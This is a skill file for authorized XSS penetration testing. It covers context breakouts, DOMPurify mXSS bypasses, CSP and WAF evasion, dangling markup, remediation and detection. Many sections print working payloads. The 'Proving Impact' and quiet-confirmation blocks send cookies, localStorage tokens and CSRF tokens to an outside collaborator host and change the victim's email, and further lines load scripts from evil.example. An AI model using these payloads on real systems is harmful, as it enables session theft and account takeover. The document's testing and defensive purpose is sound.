---
name: godmode-xss
description: "Cross-site scripting for authorized web testing: detect and exploit reflected, stored, DOM-based, and mutation (mXSS) XSS across classic and SPA stacks. Covers context-aware payload crafting (HTML, attribute, JS, URL, CSS), DOM source→sink tracing, framework-specific sinks and bypasses (Angular sandbox/CSTI, React dangerouslySetInnerHTML, Vue v-html), sanitizer bypass (DOMPurify mXSS), CSP bypass (JSONP/allowlisted-CDN gadgets, base-uri, nonce reuse, strict-dynamic script gadgets, Trusted Types gaps), dangling markup, CSS injection in sanitized HTML (CSS exfiltration, hotwiring), WAF/filter evasion, and real post-exploitation beyond alert(1): cookie/token theft, session riding, and full account takeover. Load when testing any parameter, header, path, DOM sink, postMessage, or stored field that renders into a page, or when triaging suspected XSS or a sanitizer/CSP bypass."
version: "1.2.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / Single-page app"
severity: high
difficulty: intermediate
triggers:
  - "xss"
  - "cross-site scripting"
  - "reflected xss"
  - "stored xss"
  - "dom xss"
  - "mutation xss"
  - "mxss"
  - "csp bypass"
  - "dompurify bypass"
  - "html injection"
  - "account takeover via xss"
  - "dangling markup"
  - "css injection"
  - "trusted types"
tags:
  - injection
  - web
  - client-side
  - owasp-top-10
mitre:
  - T1059.007
  - T1189
cwe:
  - CWE-79
  - CWE-80
  - CWE-116
owasp:
  - "A03:2021"
  - "A05:2025"
  - "WSTG-CLNT-01"
  - "WSTG-INPV-01"
  - "WSTG-INPV-02"
  - "WSTG-CONF-12"
capec:
  - CAPEC-63
  - CAPEC-588
tools:
  - burp-suite
  - dom-invader
  - xsstrike
  - dalfox
  - interactsh
  - eval-villain
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-waf-bypass
  - godmode-ssrf
  - godmode-rce
  - godmode-sqli
  - godmode-dom-vulns
  - godmode-clickjacking
  - godmode-cors
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Cross-site scripting"
    url: "https://portswigger.net/web-security/cross-site-scripting"
    kind: docs
  - title: "PortSwigger — XSS cheat sheet"
    url: "https://portswigger.net/web-security/cross-site-scripting/cheat-sheet"
    kind: docs
  - title: "PortSwigger Research — Bypassing CSP via DOM clobbering"
    url: "https://portswigger.net/research/bypassing-csp-via-dom-clobbering"
    kind: research
  - title: "PortSwigger Research — DOM clobbering strikes back"
    url: "https://portswigger.net/research/dom-clobbering-strikes-back"
    kind: research
  - title: "OWASP WSTG — Testing for Cross Site Scripting"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/01-Testing_for_Reflected_Cross_Site_Scripting"
    kind: standard
  - title: "OWASP DOM Clobbering Prevention Cheat Sheet"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/DOM_Clobbering_Prevention_Cheat_Sheet.html"
    kind: standard
  - title: "PayloadsAllTheThings — XSS Injection"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection"
    kind: research
  - title: "DOMPurify advisory — nesting-based mXSS (CVE-2024-47875, GHSA-mmhx-hmwv-wh4m)"
    url: "https://github.com/cure53/DOMPurify/security/advisories/GHSA-mmhx-hmwv-wh4m"
    date: "2024-10"
    kind: advisory
  - title: "NVD — CVE-2025-26791 (DOMPurify SAFE_FOR_TEMPLATES bypass)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-26791"
    date: "2025-02"
    kind: cve
  - title: "DEF CON 33 — DOMino Effect: automated DOM clobbering gadget discovery"
    url: "https://www.cs.jhu.edu/~susuyu/assets/domino/DEFCON%2033_%20DOMino%20Effect.pdf"
    date: "2025-08"
    kind: talk
  - title: "PortSwigger Research — HyperText Mischief Language (15-sanitizer mXSS survey, Gareth Heyes)"
    url: "https://portswigger.net/research/hypertext-mischief-language"
    date: "2026-12"
    kind: research
  - title: "PortSwigger Research — Scalable Vector Grief (SVG-based XSS)"
    url: "https://portswigger.net/research/scalable-vector-grief"
    kind: research
  - title: "PortSwigger Research — Bypassing Firefox's HTML Sanitizer API"
    url: "https://portswigger.net/research/bypassing-firefoxs-html-sanitizer-api"
    kind: research
  - title: "PortSwigger Research — Achieving the impossible: XSS in innerHTML without equals"
    url: "https://portswigger.net/research/achieving-the-impossible-xss-in-innerhtml-without-equals"
    kind: research
  - title: "PortSwigger Research — Abusing JavaScript frameworks to bypass XSS mitigations"
    url: "https://portswigger.net/research/abusing-javascript-frameworks-to-bypass-xss-mitigations"
    kind: research
  - title: "PortSwigger Research — Blind trust: stealing credentials through CSP"
    url: "https://portswigger.net/research/blind-trust-stealing-credentials-through-csp"
    date: "2026-11"
    kind: research
  - title: "PortSwigger Research — CSS: the bomb inside your inbox (Gareth Heyes)"
    url: "https://portswigger.net/research/css-the-bomb-inside-your-inbox"
    date: "2026-08-06"
    kind: research
  - title: "PortSwigger Research — DOM Invader v3"
    url: "https://portswigger.net/research/dom-invader-v3"
    date: "2026-12-11"
    kind: tool
  - title: "DOMPurify advisory GHSA-hrxw-jjj6-2g2j — SAFE_FOR_TEMPLATES nested-form bypass (CVE-2026-144292)"
    url: "https://github.com/cure53/DOMPurify/security/advisories/GHSA-hrxw-jjj6-2g2j"
    date: "2026-12"
    kind: advisory
  - title: "PortSwigger Research — Top 10 web hacking techniques of 2024 (Mizu, DOMPurify bypasses and fixes, #5)"
    url: "https://portswigger.net/research/top-10-web-hacking-techniques-of-2024"
    date: "2025-02"
    kind: research
  - title: "PortSwigger Web Security Academy — Dangling markup injection"
    url: "https://portswigger.net/web-security/cross-site-scripting/dangling-markup"
    kind: docs
  - title: "web.dev — Mitigate XSS with a strict Content Security Policy"
    url: "https://web.dev/articles/strict-csp"
    kind: docs
  - title: "Sonar — Encoding differentials: why charset matters (ISO-2022-JP)"
    url: "https://www.sonarsource.com/blog/encoding-differentials-why-charset-matters/"
    date: "2024-07"
    kind: research
  - title: "Sonar — mXSS: the vulnerability hiding in your code"
    url: "https://www.sonarsource.com/blog/mxss-the-vulnerability-hiding-in-your-code/"
    kind: research
  - title: "HackTricks — XSS (Cross Site Scripting)"
    url: "https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting"
    kind: research
---

# Cross-Site Scripting — Offensive Testing Methodology

XSS is the execution of attacker-controlled JavaScript in a victim's authenticated browser session. The bar for a real finding is no longer `alert(1)` — modern programs want proven impact: session/token theft, CSRF-token exfiltration, API calls as the victim, and full account takeover. The hard part today is *context* (where your input lands), *sanitizers* (DOMPurify et al.), and *CSP* (what even runs if you inject). Win those three and the payload is trivial.

> **Authorization:** Only test inputs within a written, authorized scope. Stealing real users' cookies/tokens or firing actions as other users can affect live accounts — use a canary account you control or your own second session, and gate anything that touches other users' data. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Map every sink.** Reflected (params, path, headers), stored (comments, profile, filenames, logs viewed in-app), and DOM (client-side JS writing user input to a sink).
2. **Identify the context** of each reflection: HTML text, tag attribute (quoted/unquoted), inside `<script>`, URL attribute, CSS, or an event handler. Context dictates the escape.
3. **Break out** of the context with the minimum characters, then confirm JS execution.
4. **Beat the defenses in order:** sanitizer → CSP → WAF. Each needs a different technique.
5. **Prove impact safely:** exfiltrate your *own* canary cookie/token, or demonstrate an authenticated action, to a collaborator you control.
6. **Report** with the exact context, payload, and remediation (`godmode-reporting`).

---

## Reconnaissance & Surface Mapping

Proxy the app through Burp. Catalog where input appears and *how* it is encoded there.

```text
# Reflected vectors
?q=FUZZ  &name=FUZZ  /search/FUZZ  (path)
Headers: Referer, User-Agent, X-Forwarded-For, Origin  (often logged and rendered in admin panels → stored)
# Stored vectors
profile bio, display name, comments, support tickets, filenames, CSV/export fields, SVG uploads
# DOM vectors — grep client JS for sources → sinks
sources: location.*, document.URL, document.referrer, window.name, postMessage, localStorage, document.cookie
sinks:   innerHTML, outerHTML, insertAdjacentHTML, document.write, eval, setTimeout(str),
         Function(), .src/.href=, jQuery .html()/.append(), element.setAttribute('on*', ...)
```

Use **DOM Invader** (built into Burp's browser) to auto-trace source→sink and to find DOM clobbering and `postMessage` gadgets. Use **Eval Villain** (browser extension) to hook sinks and reveal where your input reaches `eval`/`innerHTML` at runtime.

---

## Detection & Triage

Fire a **unique, harmless canary** first, then grep the response for how it was transformed. This tells you the context *and* the encoding before you craft a breakout.

```text
# Canary that survives most encoders and is greppable
gm0x"'<>`{{7*7}}
```

Decision tree from what you see reflected:

- `gm0x"'<>` **verbatim in HTML text** → inject a tag: `<img src=x onerror=...>` or `<svg onload=...>`.
- Inside a **quoted attribute** (`value="gm0x..."`) → break out: `"><svg onload=...>` or, if tag-breakout is filtered, add an event handler: `" autofocus onfocus=... x="`.
- Inside **`<script>`** as a string → break the string/statement: `';alert(document.domain)//` or `</script><svg onload=...>`.
- In a **URL sink** (`href`/`src`) → `javascript:` URI: `javascript:alert(document.domain)`.
- Angle brackets survive but get **HTML-encoded on output** (`&lt;`) → likely not HTML-context XSS; pivot to attribute/JS/DOM context or a sanitizer bypass.
- `{{7*7}}` renders as `49` → you may have **client-side template injection (CSTI)**, not plain XSS — see Angular/Vue below.
- Nothing reflects in HTTP but input flows through JS → **DOM XSS**; trace the sink.

Confirm execution without noisy `alert()` spam where OPSEC matters:

```js
// quiet confirmation — beacon to your collaborator instead of a popup
new Image().src='//<id>.oast.site/x?c='+encodeURIComponent(document.domain)
```

---

## Exploitation

### Reflected & stored — context-specific breakouts

```html
<!-- HTML text context -->
<svg onload=alert(document.domain)>
<img src=x onerror=alert(document.domain)>
<!-- quoted attribute, tag-breakout blocked: inject an event handler -->
" autofocus onfocus=alert(document.domain) tabindex=1 x="
<!-- script string context -->
'-alert(document.domain)-'
</script><svg onload=alert(document.domain)>
<!-- href/src URL context -->
javascript:alert(document.domain)
<!-- when only a few tags/attrs pass a filter, iframe srcdoc double-encodes -->
<iframe srcdoc="&lt;svg onload=alert(document.domain)&gt;"></iframe>
```

Stored XSS is higher impact (fires for every viewer, often an admin). Prioritize fields rendered in **privileged** views (admin dashboards, log/audit viewers, moderation queues) — a payload in a `User-Agent` or support ticket that an admin opens can yield an admin session.

### DOM-based XSS

Find the source→sink in JS, then craft input that reaches the sink unescaped.

```js
// Example sink
document.getElementById('out').innerHTML = location.hash.slice(1);
// Exploit URL (hash is not sent to the server → invisible in server logs)
https://target/#<img src=x onerror=alert(document.domain)>
```

`location.hash`, `window.name`, and `postMessage` are the stealthiest sources (client-only). For `postMessage` sinks, check the handler's `origin` validation — a missing/loose check means any page you control can `frame + postMessage` the payload.

### Mutation XSS (mXSS) & sanitizer bypass

mXSS abuses the fact that the browser's HTML parser *re-serializes and mutates* markup after a sanitizer has approved it. A string that is inert when the sanitizer sees it becomes a live script after the DOM "fixes up" nesting. This is the main way to beat DOMPurify.

```html
<!-- Classic mXSS shape: foreign-content / nesting confusion the parser rewrites.
     Exact working payloads are version-specific; test against the target's build. -->
<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>
<!-- SVG/MathML namespace confusion flips parsing rules on reserialization -->
<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">
```

If the target bundles DOMPurify, fingerprint its version (`DOMPurify.version` in console, or source maps) and match it to a known bypass below. Report the exact version — the fix is "upgrade."

### Framework-specific sinks

```text
# Angular — CSTI / sandbox. If {{7*7}} => 49, you have expression injection.
{{constructor.constructor('alert(document.domain)')()}}
{{$on.constructor('alert(1)')()}}        # older Angular
# Modern Angular escapes interpolation; the real risk is bypassSecurityTrust* / [innerHTML]
# with a trustedResourceUrl sink, or ng-template injection.

# React — JSX auto-escapes text. The sink is dangerouslySetInnerHTML={{__html: userInput}}
# and href={userInput} ("javascript:" URIs). Also unvalidated <a href> / img src props.

# Vue — mustache {{ }} escapes; the sink is v-html="userInput".
{{_c.constructor('alert(1)')()}}         # Vue 2 template/expression contexts
# Vue 3 removed many gadgets; focus on v-html and dynamic :href.

# Handlebars/other logic-less templates => see godmode-ssti for SERVER-side rendering.
```

Rule of thumb: in a modern SPA, text interpolation is safe; the bug is almost always a **raw-HTML sink** (`v-html`, `dangerouslySetInnerHTML`, `[innerHTML]`, `bypassSecurityTrust*`) or a **URL binding** accepting `javascript:`.

### DOM clobbering (when script injection is blocked but HTML injection isn't)

When you can inject HTML but not `<script>`/event handlers (markdown renderers, strict sanitizers that allow `id`/`name`), you can *clobber* a global variable or property the app's own JS reads, redirecting it to a value you control. This is the bridge to CSP bypass (below).

```html
<!-- clobber window.CONFIG.url that the app later uses in a script src / fetch -->
<a id="CONFIG"><a id="CONFIG" name="url" href="https://evil.example/x.js">
<!-- two-element form to clobber a nested property (DOM collections) -->
<form id="x"><input name="attributes"></form>
```

Deeper DOM-only work (postMessage origin checks and `targetOrigin` leaks, clobbering gadget catalogues, DOM Invader v3 clobbering scans) lives in `godmode-dom-vulns`.

### CSS injection in sanitized HTML (no script needed)

Sanitizers and webmail filters often allow `<style>` or `style=` while blocking script. Gareth Heyes' "CSS: the bomb inside your inbox" (PortSwigger Research, 2026-08-06) shows how far that goes:

- **Attribute-selector exfiltration:** nested `a[href^="..."]` / `[href*="..."]` rules with `background:url(//<id>.oast.site/?p=...)` leak a token in chunks (demonstrated on a login-link token).
- **Exfiltration without external requests:** a font-height oracle (`@font-face` + `unicode-range` + `descent-override`) combined with `@keyframes` and `if(style())` selects which off-screen link is visible, so the victim's own click carries the data.
- **CSS hotwiring:** a full-screen `:before`/`:after` (`position:fixed; width:100%; height:100%; content:" "`) inherits the host element's click handler, so any click fires a hidden UI action; `<label for=...>` clicks controls outside the message. Same-page UI redress, see `godmode-clickjacking`.
- **Sanitizer and proxy differentials:** CSSOM read-back decodes escaped `@media`/`@keyframes` names into new selectors; `image-set()`, `@import` and `var()` fallbacks reach external hosts past image proxies.

Test: which of `<style>`, `style=`, `position:fixed`, `:has()`, `@font-face`, `@import`, `image-set()` and `label for` survive; then prove with one OAST hit from your own message. The author's repository (github.com/portswigger/css-the-bomb-inside-your-inbox) holds the per-technique PoCs.

---

## Payload Arsenal

High-signal, context-first selection below. The **exhaustive copy-paste set** — every context breakout, tagless/attributeless/parens-less variant, polyglots, CSP-bypass gadgets, framework sinks (Angular/React/Vue/Svelte/Next/htmx), SVG/MathML mXSS shapes, sanitizer-specific bypasses, and exfil/ATO payloads — is in [`arsenal.md`](arsenal.md). Fingerprint the context, sanitizer, and CSP first; pick the matching block, don't spray.

```html
<!-- POLYGLOT: one string that fires in HTML-text, attribute, script-string, and comment contexts -->
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
<!-- HTML text -->
<svg onload=alert(document.domain)>            <img src=x onerror=alert(document.domain)>
<details open ontoggle=alert(1)>               <video><source onerror=alert(1)>
<!-- quoted attribute, tag-breakout filtered → inject a handler -->
" autofocus onfocus=alert(document.domain) tabindex=1 x="
<!-- script-string context breakouts -->
'-alert(document.domain)-'        \'-alert(1)//        </script><svg onload=alert(1)>
<!-- URL/href context -->
javascript:alert(document.domain)                 data:text/html,<script>alert(1)</script>
<!-- entity-decoded inside attributes -->
<a href="javascript&colon;alert(1)">x</a>         <a href="&#106;avascript:alert(1)">x</a>
<!-- mXSS, CSP and dangling-markup shapes: see the sections above and arsenal.md §9, §12, §14 -->
```

---

## Current Techniques & Recent CVEs

Keep dated and sourced; refresh on every `last_verified` bump. Verify fix versions against the vendor release notes before reporting.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2024-10 | **CVE-2024-47875 — nesting-based mXSS bypass** | DOMPurify < 2.5.0 / < 3.1.3 | Deeply nested markup defeats depth checks; fix adds stricter nesting handling — Cure53 advisory |
| 2024-09 | **CVE-2024-45801 — related nesting bypass** | DOMPurify (pre-fix branches) | Second nesting route; backporters must take both — GHSA / GitLab advisory |
| 2025-02 | **CVE-2025-26791 — SAFE_FOR_TEMPLATES regex bypass** | DOMPurify < 3.2.4 with `SAFE_FOR_TEMPLATES` | Template-literal handling lets `${}` survive sanitization — NVD |
| 2025-08 | **DOMino Effect — automated clobbering gadget discovery** | Sites reusing popular client libs (e.g. Google API client gadgets) | Tooling to auto-find clobbering→XSS gadgets; cites DOM-clobbering XSS CVEs — DEF CON 33 |
| 2026-12 | **HyperText Mischief Language — 15-sanitizer mXSS survey** (Gareth Heyes) | symfony/html-sanitizer, AntiSamy, Loofah, OWASP java-html-sanitizer, HtmlSanitizer (.NET), and more across JS/PHP/Java/.NET/Python/Rust/Ruby | New mXSS via a modern HTML feature that streams a `<template>`'s content into a location marked by a processing instruction; a raw-text `<style>` reparses when moved into MathML/SVG. Verify each lib's current patch — PortSwigger Research |
| 2024–2025 | **DOMPurify mXSS via MathML/SVG namespace confusion** | DOMPurify + browsers that mutate foreign content on reserialization | Serialization of foreign content yields a live `<img onerror>` after approval; CVE-2024-47875 / -45801 class. Mizu's "Exploring the DOMPurify library: Bypasses and Fixes" was #5 of PortSwigger's Top 10 of 2024 — Cure53 advisories |
| 2026-12 | **CVE-2026-144292 — DOMPurify `SAFE_FOR_TEMPLATES` nested-form bypass** | DOMPurify < 3.5.0 with `SAFE_FOR_TEMPLATES` whose output is reparsed and compiled by a template engine | Brace fragments stay split during sanitization and join when nested `<form>` elements are reparsed via `innerHTML` — GHSA-hrxw-jjj6-2g2j |
| 2026-08 | **CSS: the bomb inside your inbox** — CSS-only exfiltration, CSS hotwiring, CSSOM mutation, sanitizer/image-proxy bypasses | Webmail and any app rendering untrusted CSS | Gareth Heyes, PortSwigger Research 2026-08-06 (Fastmail bugs fixed; several vendors disputed) |
| 2026-12 | **DOM Invader v3** (Burp 2026.12.2) — rewritten; DOM clobbering, HTML-attribute gadget and URL-parameter scans; "Defences" verdict from CSP/Trusted Types; postMessage on BroadcastChannel/MessagePort/workers; command API for agents | DOM XSS triage | PortSwigger Research 2026-12-11 |
| ongoing | **Scalable Vector Grief — SVG as a persistent XSS carrier** | Apps that store/serve user SVG inline or same-origin | `<svg>` with `<script>`/`<foreignObject>`/animated `href`; inline SVG runs script in the host origin — PortSwigger Research |
| 2026-11 | **Blind trust — stealing credentials through CSP** | Strict policies such as `default-src 'none'` that omit `form-action` | Scriptless credential theft through injected markup (a form posting back to the page, `<meta>` referrer/refresh tricks); `form-action` does not fall back to `default-src` — PortSwigger Research |
| 2022-06 (historical) | **Firefox Sanitizer API bypass** (SVG `<use href>`) | The old, pre-standard Firefox Sanitizer API, fixed 2022 | Useful background only. The standardised `Element.setHTML()` now ships in Firefox (148) and Chromium, not Safari: test it on its own merits — PortSwigger Research |
| 2026-11 | **XSS in innerHTML without `=`** (Masato Kinugawa) | Filters that block `=` | The customizable-select `<selectedcontent>` element clones markup so SVG script runs from an injection with no `=`; Chromium fixed per the post — PortSwigger Research |
| ongoing | **CSP bypass via DOM clobbering** | `script-src` relying on a var the page reads for nonces/base | Clobber the config the loader trusts — PortSwigger research |
| ongoing | **Framework-gadget CSP bypass** (Angular/Vue/etc. on allowlist) | `unsafe-eval` or an allowlisted framework host | Trusted framework interprets injected markup as code — PortSwigger "Abusing JS frameworks" |

If you cannot confirm an exact CVE/fix version, cite the technique and the vendor advisory rather than guessing a number. The DOMPurify CVEs (`2024-47875`, `2024-45801`, `2025-26791`, `2026-144292`) are all "upgrade to the latest build" fixes — report the exact `DOMPurify.version`.

---

## Bypass Playbook

Each bypass is tied to the defense it defeats. The **full playbook** — exhaustive WAF/filter evasion, the complete CSP-bypass decision matrix (JSONP, `strict-dynamic`, `unsafe-eval`, missing `base-uri`/`object-src`, nonce reuse/predictability, DOM clobbering, Trusted Types gaps), sanitizer-version-specific bypasses, and dangling-markup exfil — is in [`bypasses.md`](bypasses.md). Cross-surface WAF evasion lives in `godmode-waf-bypass`. **Fingerprint first:** read the CSP header/`<meta>`, identify the sanitizer and its version (`DOMPurify.version`), and probe the WAF before crafting.

| Defense in place | Bypass class |
|---|---|
| WAF signature on `<script>`/`alert`/`on*=` | tagless/attributeless vectors, keyword-build, entity/encoding, case toggle, exotic tags (`<details ontoggle>`, `<marquee onstart>`) |
| HTML sanitizer (DOMPurify et al.) | mXSS via foreign-content/namespace confusion + browser reserialization; version-specific gadget |
| CSP `script-src` allowlist | JSONP on an allowlisted host; framework gadget; `strict-dynamic` trust propagation |
| CSP without `base-uri` | `<base href>` relative-script hijack (`object-src` gaps mattered for plugins, now historical) |
| CSP nonce-based | DOM-clobber the config that supplies the nonce/loader; predictable/reused nonce |
| Scripting fully blocked | dangling markup, CSS exfiltration, injected forms where `form-action` is missing |
| Trusted Types enforced | find a sink outside TT coverage (`javascript:` navigation, `setAttribute` on non-TT attrs, server-side HTML) or a permissive/default policy that returns its input |

### Filter evasion (character/keyword blocks)

No-parentheses (`<svg onload=alert`1`>`), name-building (`window['al'+'ert']`), case toggling, rare tags (`<details open ontoggle>`), attribute entities (`javascript&colon;`) and whitespace splits are in [bypasses](bypasses.md) §1 and [arsenal](arsenal.md) §5-6; cross-surface WAF evasion is in `godmode-waf-bypass`.

### CSP bypass and dangling markup (what runs, or leaks, after injection)

Fingerprint the policy first (`Content-Security-Policy` header or `<meta>`; WSTG-CONF-12 covers CSP review), then pick the gap:

```text
# 1. Allowlist policies: any allowlisted host that serves JSONP, a callback API or user content
<script src="https://allowed.cdn/jsonp?callback=alert(document.domain)//"></script>
# 2. Allowlisted CDN that hosts an old framework (Angular 1.x on a cdnjs-style allowlist) -> CSTI gadget
<script src="https://allowed.cdn/angular.js/1.x/angular.min.js"></script><div ng-app>{{constructor.constructor('alert(1)')()}}</div>
# 3. base-uri missing + nonced/relative scripts -> <base href=//evil.example/> hijacks relative loads
# 4. Nonce reused across responses (cached page, static nonce) -> reuse it in <script nonce=...>
#    (browsers hide the nonce attribute from DOM/CSS reads, so you must see it in the raw response)
# 5. 'strict-dynamic': host allowlists are ignored, but scripts created by a TRUSTED script are trusted ->
#    inject data that a trusted loader turns into a script (data-src, config objects, DOM clobbering)
# 6. 'unsafe-eval' -> template/framework gadgets; 'unsafe-inline' without nonce/hash -> plain inline
# 7. Report-Only header -> nothing is enforced
```

The usual wins in current targets: a JSONP or old-framework host on the allowlist, a missing `base-uri`, a reused nonce on a cached page, or a script gadget under `strict-dynamic`. `object-src` routes depended on plugins (Flash ended in 2020) and are historical; keep `object-src 'none'` in remediation anyway. Trusted Types (Baseline across Chrome, Firefox and Safari since 2026) block string-to-sink DOM XSS when enforced: look for sinks it does not cover and for a permissive default policy.

When scripting is fully blocked, leak instead of execute (also CSS injection above; full matrix in [bypasses](bypasses.md) §3):

```html
<!-- Dangling markup: everything up to the next ' goes to your server as part of the URL -->
<img src='//<id>.oast.site/log?x=
<!-- Chrome blocks resource URLs that contain both a raw newline and "<" (PortSwigger Academy), so when
     the swallowed markup spans lines use a navigation that leaks instead: -->
<a href='//<id>.oast.site/log?x=          <!-- needs a click -->
<base target='                            <!-- classic window.name leak on the next navigation; verify per browser -->
<!-- form-action missing (it does NOT fall back to default-src): an injected form posts page data out -->
<form action='//<id>.oast.site/log'><button>Continue</button><textarea name=x>
```

---

## Proving Impact (Safe PoC)

Go beyond `alert(1)`. Use a **canary account you control** and send proof to *your* collaborator — never exfiltrate real users' data.

```js
// 1. Session/cookie theft (only non-HttpOnly cookies are reachable via JS)
new Image().src='//<id>.oast.site/c?'+encodeURIComponent(document.cookie);
// 2. Token theft from storage (common in SPAs: JWT in localStorage)
fetch('//<id>.oast.site/t?'+encodeURIComponent(localStorage.getItem('access_token')));
// 3. Exfiltrate anti-CSRF token from the DOM to enable a privileged action
fetch('//<id>.oast.site/csrf?'+document.querySelector('[name=csrf]').value);
// 4. Account takeover: use the victim's session to change email/add an OAuth app
fetch('/api/account/email',{method:'POST',credentials:'include',
  headers:{'content-type':'application/json'},
  body:JSON.stringify({email:'attacker+canary@yourdomain.test'})});
```

For the report, capture: the vulnerable request/response showing the reflection/sink, the exact payload, a screenshot of execution, and (for stored) which viewer role triggers it. Prefer demonstrating ATO on your own second account rather than hijacking a real one.

---

## Detection / Defender View

- **In logs:** request parameters/headers containing `<`, `on\w+=`, `javascript:`, `<svg`, `<img`, `srcdoc`, backticks; sudden outbound requests from clients to unknown domains (exfil beacons); `Referer`/`User-Agent` carrying HTML (stored-XSS seeding of admin views).
- **Signatures/queries:** WAF rules (OWASP CRS 941xxx) for XSS patterns; CSP **`report-uri`/`report-to`** violation reports are a high-signal detection — a spike in `script-src`/`base-uri`/`object-src` violations often means an injection attempt in progress.
- **Hunt:** admin/privileged accounts loading resources from external hosts; `document.cookie`/`localStorage` reads followed by fetch/Image to new domains (client telemetry/RASP); repeated distinct payload shapes against one field (fuzzing).
- **Client telemetry:** Trusted Types violation reports pinpoint the exact sink an attacker reached.

## Remediation

- **Context-aware output encoding** at every sink — HTML-entity-encode in HTML/attribute context, JS-string-encode in script context, URL-encode in URL context. Use the framework's auto-escaping and never bypass it.
- **Avoid raw-HTML sinks.** No `innerHTML`/`v-html`/`dangerouslySetInnerHTML`/`[innerHTML]`/`bypassSecurityTrust*` on user data. Where HTML must be rendered, sanitize with an up-to-date **DOMPurify** (pin a current version; the CVEs above are "upgrade" fixes) and keep it patched.
- **Adopt Trusted Types** (`Content-Security-Policy: require-trusted-types-for 'script'`) to make dangerous DOM sinks throw unless input passes a policy — this structurally kills most DOM XSS.
- **Strict CSP as defense-in-depth:** nonce- or hash-based `script-src` with `'strict-dynamic'`, plus explicit `object-src 'none'`, `base-uri 'none'` and `form-action 'self'`; generate a fresh nonce per response (never on cached pages); do not allowlist hosts that serve JSONP/user content (web.dev strict CSP guide).
- **Untrusted CSS:** render user HTML in a sandboxed iframe, strip `position:fixed`, `@import`, `@font-face` and remote `url()`/`image-set()`, and restrict `:has()`-style selectors (Heyes, 2026-08).
- **Cookies `HttpOnly` + `Secure` + `SameSite`**; keep tokens out of JS-readable storage where possible.
- **Validate `postMessage` origins** and `targetOrigin`; validate `javascript:`/`data:` out of URL bindings.

## Engagement Cheatsheet

```bash
# 1. canary to find context + encoding
gm0x"'<>`{{7*7}}   -> grep response for how it was transformed
# 2. break out per context
HTML:  <svg onload=alert(document.domain)>
attr:  " autofocus onfocus=alert(document.domain) x="
JS:    '-alert(document.domain)-'
URL:   javascript:alert(document.domain)
DOM:   #<img src=x onerror=alert(document.domain)>
# 3. beat defenses in order
sanitizer -> mXSS (nesting / SVG-MathML)   CSP -> JSONP/base-uri/clobbering   WAF -> encoding/no-parens
# 4. automate discovery
dalfox url 'https://target/?q=FUZZ'      python3 xsstrike.py -u 'https://target/?q=FUZZ'
# 5. prove impact to YOUR collaborator, then report with context + remediation
```

## Pitfalls & OPSEC

- `alert()` is blocked/annoying in some contexts — use `print()`, `confirm()`, or a quiet OAST beacon to confirm.
- HttpOnly cookies are invisible to JS; "cookie theft" fails silently — pivot to token/CSRF-token theft or in-session actions.
- Reflected ≠ exploitable: if angle brackets are HTML-encoded on output, you need a different context, not more payloads.
- Stored payloads can fire for **real users/admins** — scope carefully, use benign PoCs, and clean up test artifacts.
- DOM XSS via `location.hash`/`window.name` leaves little or no server-side evidence but still executes — note it in the report.
- Sanitizer bypasses are version-specific; a payload that works on one DOMPurify build fails on another — fingerprint first.
- Blind/stored XSS may fire hours later in an admin panel — tag each payload with a unique ID so you can attribute the callback.

## Key References

- CWE-79 (XSS), CWE-80, CWE-116 (improper encoding); OWASP A03:2021 / A05:2025 Injection; WSTG-CLNT-01 / WSTG-INPV-01 / WSTG-INPV-02 / WSTG-CONF-12 (CSP); CAPEC-63 / CAPEC-588; ATT&CK T1059.007, T1189.
- PortSwigger Web Security Academy — Cross-site scripting, and the XSS cheat sheet — https://portswigger.net/web-security/cross-site-scripting
- PortSwigger Research — Bypassing CSP via DOM clobbering; DOM clobbering strikes back — https://portswigger.net/research
- OWASP WSTG — Testing for XSS; OWASP DOM Clobbering Prevention Cheat Sheet — https://owasp.org
- PayloadsAllTheThings — XSS Injection — https://github.com/swisskyrepo/PayloadsAllTheThings
- DOMPurify advisories — CVE-2024-47875, CVE-2024-45801, CVE-2025-26791, CVE-2026-144292 — https://github.com/cure53/DOMPurify/security/advisories
- DEF CON 33 — DOMino Effect (DOM clobbering gadget discovery, 2025)
- PortSwigger Research — CSS: the bomb inside your inbox (2026-08-06) — https://portswigger.net/research/css-the-bomb-inside-your-inbox
- PortSwigger Research — DOM Invader v3 (2026-12-11) — https://portswigger.net/research/dom-invader-v3
- DOMPurify GHSA-hrxw-jjj6-2g2j (CVE-2026-144292) — https://github.com/cure53/DOMPurify/security/advisories/GHSA-hrxw-jjj6-2g2j
- PortSwigger Academy — Dangling markup injection — https://portswigger.net/web-security/cross-site-scripting/dangling-markup ; web.dev — Strict CSP — https://web.dev/articles/strict-csp
- Sonar — Encoding differentials: why charset matters (2024-07) — https://www.sonarsource.com/blog/encoding-differentials-why-charset-matters/
- PortSwigger Research — Top 10 web hacking techniques of 2024 — https://portswigger.net/research/top-10-web-hacking-techniques-of-2024
- PortSwigger Research — HyperText Mischief Language (2026-12, 15-sanitizer mXSS survey), Scalable Vector Grief, Bypassing Firefox's HTML Sanitizer API, XSS in innerHTML without equals, Abusing JS frameworks, Blind trust: stealing credentials through CSP — https://portswigger.net/research
- Sonar — mXSS: the vulnerability hiding in your code — https://www.sonarsource.com/blog/mxss-the-vulnerability-hiding-in-your-code/
- Companion files in this skill folder: `arsenal.md` (full payloads), `bypasses.md` (full WAF/CSP/sanitizer bypasses)
- HackTricks — XSS — https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting
